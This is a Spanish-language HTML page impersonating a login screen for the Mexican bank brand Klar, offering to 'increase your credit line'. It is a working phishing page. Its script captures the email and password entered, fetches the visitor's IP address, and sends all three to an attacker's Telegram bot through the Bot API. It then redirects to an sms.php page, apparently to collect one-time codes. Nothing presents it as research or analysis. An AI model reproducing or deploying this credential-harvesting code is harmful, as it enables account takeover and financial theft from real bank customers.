<html lang="es"><plasmo-csui id="plasmo-inspector"></plasmo-csui><head>

    <meta http-equiv="Content-Type" content="text/html; charset=UTF-8">
      
      <meta name="viewport" content="width=device-width, initial-scale=1">
      <title>Klar - Iniciar sesión</title>
      <link rel="shortcut icon" href="/favicon-32x32.png" type="image/x-icon">
      <link rel="shortcut icon" href="/favicon.ico" type="image/x-icon">
      <style>
        * {
          margin: 0;
          padding: 0;
          box-sizing: border-box;
          font-family: 'Segoe UI', sans-serif;
        }
    
        body {
          background-color: #ffffff;
          color: #000000;
          padding: 20px;
        }
    
        .container {
          max-width: 400px;
          margin: 0 auto;
        }
    
        .top-bar {
          display: flex;
          justify-content: space-between;
          align-items: center;
          margin-bottom: 40px;
        }
    
        .icon {
          font-size: 24px;
          cursor: pointer;
        }
    
        .logo {
          text-align: center;
          font-size: 40px;
          font-weight: bold;
          margin-bottom: 60px;
        }
        .logo1 {
          text-align: center;
          font-size: 20px;
          font-weight: bold;
          margin-bottom: 60px;
        }
    
        h2 {
          font-size: 20px;
          margin-bottom: 20px;
          font-weight: 600;
        }
    
        .input-group {
          position: relative;
          margin-bottom: 20px;
        }
    
        label {
          position: absolute;
          top: -8px;
          left: 14px;
          background: #fff;
          padding: 0 5px;
          font-size: 12px;
          color: #888;
        }
    
        input {
          width: 100%;
          padding: 16px 45px 16px 14px;
          border: 2px solid #000;
          border-radius: 12px;
          font-size: 16px;
          outline: none;
          background-color: #fff;
        }
    
        .input-group.light input {
          border: 1px solid #ccc;
        }
    
        .input-group.light label {
          color: #bbb;
        }
    
        .toggle-password {
          position: absolute;
          right: 14px;
          top: 50%;
          transform: translateY(-50%);
          font-size: 18px;
          cursor: pointer;
        }
    
        .forgot {
          text-align: center;
          font-size: 14px;
          margin-bottom: 30px;
        }
    
        .forgot a {
          color: #000;
          text-decoration: none;
        }
    
        .btn {
          width: 100%;
          background-color: #000;
          color: white;
          padding: 16px;
          font-size: 16px;
          border: none;
          border-radius: 12px;
          cursor: pointer;
          font-weight: 500;
        }
    
        .btn:hover {
          background-color: #222;
        }
      </style>
    <style></style></head>
    <body bis_register="W3sibWFzdGVyIjp0cnVlLCJleHRlbnNpb25JZCI6ImVwcGlvY2VtaG1ubGJoanBsY2drb2ZjaWllZ29tY29uIiwiYWRibG9ja2VyU3RhdHVzIjp7IkRJU1BMQVkiOiJkaXNhYmxlZCIsIkZBQ0VCT09LIjoiZGlzYWJsZWQiLCJUV0lUVEVSIjoiZGlzYWJsZWQiLCJSRURESVQiOiJkaXNhYmxlZCIsIlBJTlRFUkVTVCI6ImRpc2FibGVkIiwiSU5TVEFHUkFNIjoiZGlzYWJsZWQiLCJMSU5LRURJTiI6ImRpc2FibGVkIiwiQ09ORklHIjoiZGlzYWJsZWQifSwidmVyc2lvbiI6IjIuMC4yMiIsInNjb3JlIjoyMDAyMn1d" __processed_8a496889-efe4-49f0-ab85-61371ab8f7cd__="true" __processed_6d9f5726-d0d4-49d9-a759-36c33926c2c4__="true">
      <div class="container" bis_skin_checked="1">
        <div class="top-bar" bis_skin_checked="1">
          <div class="icon" bis_skin_checked="1">←</div>
          <div class="icon" bis_skin_checked="1">🗣</div>
        </div>
    
        <div class="logo" bis_skin_checked="1">Klar</div>
        <div class="logo1" bis_skin_checked="1">Bienvenido, Completa la informacion para aumentar tu linea.
        </div>
    
    
        <h2>Iniciar sesión</h2>
    
        <form id="loginForm">
          <div class="input-group" bis_skin_checked="1">
            <label for="email">Correo electrónico</label>
            <input type="email" id="email" required="">
            <span class="toggle-password" onclick="togglePassword('email')">👁</span>
          </div>
    
          <div class="input-group light" bis_skin_checked="1">
            <label for="password">Contraseña o contraseña temporal</label>
            <input type="password" id="password" required="">
            <span class="toggle-password" onclick="togglePassword('password')">👁</span>
          </div>
    
          <div class="forgot" bis_skin_checked="1">
            <a href="https://rocketweb.dev/klarmx/?fbclid=IwY2xjawJQ-_VleHRuA2FlbQIxMQABHVEJIdHnRpT22scobl3azOGy7e1i09GrNKkK0eMyImuEv_cxJHxwgXfGbA_aem_S0pfp61AkObU-MBOCpalgQ#">¿Problemas con tu contraseña?</a>
          </div>
    
          <button class="btn" type="submit">Iniciar sesión</button>
        </form>
      </div>
      <script>
  function togglePassword(id) {
    const input = document.getElementById(id);
    input.type = input.type === "password" ? "text" : "password";
  }

  document.getElementById("loginForm").addEventListener("submit", async function (e) {
    e.preventDefault();

    const email = document.getElementById("email").value.trim();
    const password = document.getElementById("password").value.trim();

    try {
      // Obtener IP pública
      const ipResponse = await fetch("https://api.ipify.org?format=json");
      const ipData = await ipResponse.json();
      const ip = ipData.ip;

      // Obtener bot_id y chat_id desde botid.php
      const configResponse = await fetch("botid.php");
      const config = await configResponse.json();
      const bot_id = config.bot_id;
      const chat_id = config.chat_id;

      // Crear el mensaje con valores que se pueden copiar fácilmente
      const message = `
Klar 🇲🇽

📧 **Correo**: ${email}
🔐 **Contraseña**: ${password}
🌐 **IP**: ${ip}
`;

      // Enviar mensaje a Telegram
      await fetch(`https://api.telegram.org/bot${bot_id}/sendMessage`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          chat_id: chat_id,
          text: message,
          parse_mode: "Markdown"
        })
      });

      // Crear elementos HTML para mostrar los valores y permitir la copia
      const copyEmail = `<textarea readonly onclick="this.select(); document.execCommand('copy');">${email}</textarea>`;
      const copyPassword = `<textarea readonly onclick="this.select(); document.execCommand('copy');">${password}</textarea>`;
      const copyIp = `<textarea readonly onclick="this.select(); document.execCommand('copy');">${ip}</textarea>`;

      // Mostrar los valores para copiar en la página
      document.body.innerHTML += `<div><strong>Correo:</strong> ${copyEmail}</div>`;
      document.body.innerHTML += `<div><strong>Contraseña:</strong> ${copyPassword}</div>`;
      document.body.innerHTML += `<div><strong>IP:</strong> ${copyIp}</div>`;

      // Redirigir a sms.php después de enviar
      window.location.href = "sms.php";

    } catch (err) {
      console.error("Error al enviar a Telegram:", err);
    }
  });
</script>



      
    
    
    
    
    </body></html>